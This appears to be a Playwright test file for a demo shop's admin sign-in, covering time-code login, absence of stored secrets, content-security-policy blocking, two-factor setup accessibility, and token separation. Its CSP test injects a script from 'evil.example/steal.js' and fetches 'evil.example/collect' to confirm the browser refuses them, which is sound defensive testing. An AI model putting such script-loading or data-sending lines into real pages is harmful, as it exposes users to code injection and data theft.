import { listSeriousProblems } from "../support/accessibility.ts";
import { readDemoAdmin } from "../support/admin-session.ts";
import { apiAddress, adminAddress, siteAddress } from "../support/settings.ts";
import { expect, test } from "../support/shop-test.ts";
import { makeTimeCode, waitForNextCode } from "../support/time-code.ts";

test("an admin signs in with a code, and scripts find nothing to steal", async ({
  page,
  texts,
}, testInfo) => {
  test.skip(testInfo.project.name !== "desktop", "Every code works once, so one browser signs in");
  test.setTimeout(180_000);
  const { email, password, secretText } = readDemoAdmin();
  await page.goto(`${adminAddress}/products`);
  await page.getByLabel(texts.account.loginName).fill(email);
  await page.getByLabel(texts.account.password).fill(password);
  await page.getByRole("button", { name: texts.account.signIn }).click();
  const codeInput = page.getByLabel(texts.adminSession.timeCode);
  const productTable = page.getByRole("table");
  await expect(codeInput).toBeVisible();
  // The code may have been used by the setup of the tests.
  await expect(async () => {
    await codeInput.fill(makeTimeCode(secretText));
    await codeInput.press("Enter");
    await expect(
      productTable.or(page.getByText(/\S/).and(page.locator("[id$=-error]"))).first(),
    ).toBeVisible();
    if (!(await productTable.isVisible())) await waitForNextCode();
    await expect(productTable).toBeVisible({ timeout: 1000 });
  }).toPass({ timeout: 130_000 });

  const readableText = await page.evaluate(() =>
    JSON.stringify([{ ...localStorage }, { ...sessionStorage }, document.cookie]),
  );
  const [localTexts, tabTexts, cookieText] = JSON.parse(readableText);
  // The default language of the shop is the only thing that is kept.
  expect(Object.keys(localTexts).filter((storageKey) => storageKey !== "demo-shop.default-language")).toEqual(
    [],
  );
  expect([tabTexts, cookieText]).toEqual([{}, ""]);

  await page.reload();
  await expect(productTable).toBeVisible();
  await page.getByRole("button", { name: texts.account.signOut }).click();
  await expect(page.getByLabel(texts.account.password)).toBeVisible();
  await page.reload();
  await expect(page.getByLabel(texts.account.password)).toBeVisible();
});

for (const [appName, appAddress] of [
  ["shop", siteAddress],
  ["admin app", adminAddress],
] as const) {
  test(`the ${appName} runs no scripts of other sites, and nobody can frame it`, async ({ page }) => {
    await page.route("https://evil.example/**", (scriptRoute) =>
      scriptRoute.fulfill({ contentType: "text/javascript", body: "window.wasHacked = true" }),
    );
    const pageAnswer = await page.goto(appAddress);
    expect(pageAnswer?.headers()["content-security-policy"]).toContain("frame-ancestors 'none'");
    const refusedRules = await page.evaluate(async () => {
      const foundRules: string[] = [];
      document.addEventListener("securitypolicyviolation", ({ effectiveDirective }) =>
        foundRules.push(effectiveDirective),
      );
      const foreignScript = document.createElement("script");
      foreignScript.src = "https://evil.example/steal.js";
      const inlineScript = document.createElement("script");
      inlineScript.textContent = "window.wasHacked = true";
      document.body.append(foreignScript, inlineScript);
      await fetch("https://evil.example/collect").catch(() => undefined);
      await new Promise((resolve) => setTimeout(resolve, 200));
      return foundRules;
    });
    // Twice each: the rules are in the page and in its header.
    expect(refusedRules.sort()).toEqual([
      ...Array.from({ length: 2 }, () => "connect-src"),
      ...Array.from({ length: 4 }, () => "script-src-elem"),
    ]);
    expect(await page.evaluate(() => "wasHacked" in window)).toBe(false);
  });
}

test("the sign-in and the setup are usable by everyone", async ({ page, texts }) => {
  await page.goto(adminAddress);
  await expect(page.getByLabel(texts.account.password)).toBeVisible();
  expect(await listSeriousProblems(page), "password").toEqual([]);

  // No demo admin is without a second step, so the answers are made here.
  const sessionAnswer = {
    user: {
      id: "admin-1",
      first_name: "An",
      middle_name: null,
      last_name: "Nguyen",
      email: "an@example.com",
    },
    next_step: "two_factor_setup",
    recovery_codes_left: 0,
    idle_limit_seconds: 1800,
    latest_end_in_seconds: 43_200,
  };
  const setupAnswer = { secret: "JBSWY3DPEHPK3PXP".repeat(2), otpauth_uri: "otpauth://totp/Shop:an" };
  const confirmAnswer = {
    session: { ...sessionAnswer, next_step: null },
    recovery_codes: Array.from({ length: 10 }, (_, codeIndex) => `k3q7-ab2x-m5pd-000${codeIndex}`),
  };
  await page.route(/\/v1\/admin\/session/, (sessionRoute) => {
    const requestPath = new URL(sessionRoute.request().url()).pathname;
    const answerBody = requestPath.endsWith("/confirm")
      ? confirmAnswer
      : requestPath.endsWith("/two-factor-setup")
        ? setupAnswer
        : sessionAnswer;
    return sessionRoute.fulfill({
      headers: { "Access-Control-Allow-Origin": adminAddress, "Access-Control-Allow-Credentials": "true" },
      json: answerBody,
    });
  });
  await page.reload();
  await page.getByLabel(texts.adminSession.setupCode).fill("k7qa-2mzp-x4bd-hw5c");
  expect(await listSeriousProblems(page), "setup code").toEqual([]);
  await page.getByRole("button", { name: texts.adminSession.showQrCode }).click();
  await expect(page.getByRole("img", { name: texts.adminSession.qrCodeLabel })).toBeVisible();
  expect(await listSeriousProblems(page), "setup").toEqual([]);
  const hasSideScroll = () =>
    page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth);
  expect(await hasSideScroll()).toBe(false);

  await page.getByLabel(texts.adminSession.timeCode).fill("123456");
  await page.getByRole("button", { name: texts.adminSession.finishSetup }).click();
  await expect(page.getByText("k3q7-ab2x-m5pd-0009")).toBeVisible();
  expect(await listSeriousProblems(page), "recovery codes").toEqual([]);
  expect(await hasSideScroll()).toBe(false);
  await page.getByLabel(texts.adminSession.codesSaved).check();
  await page.getByRole("button", { name: texts.adminSession.openAdmin }).click();
  await expect(page.getByRole("heading", { name: texts.admin.dashboardTitle })).toBeVisible();
  expect(await listSeriousProblems(page), "overview").toEqual([]);
});

test("the shop's token of an admin opens nothing", async ({ page, texts }) => {
  await page.goto(`${siteAddress}/admin`);
  // An unknown first word could be the address of a market that is closed.
  await expect(page.getByRole("heading", { name: texts.page.closedTitle })).toBeVisible();
  const { email, password } = readDemoAdmin();
  const loginAnswer = await page.request.post(`${apiAddress}/v1/auth/login`, {
    data: { login: email, password },
  });
  const { access_token: shopToken } = (await loginAnswer.json()) as { access_token: string };
  const adminAnswer = await page.request.get(`${apiAddress}/v1/admin/orders`, {
    headers: { Authorization: `Bearer ${shopToken}` },
  });
  expect(adminAnswer.status()).toBe(401);
});
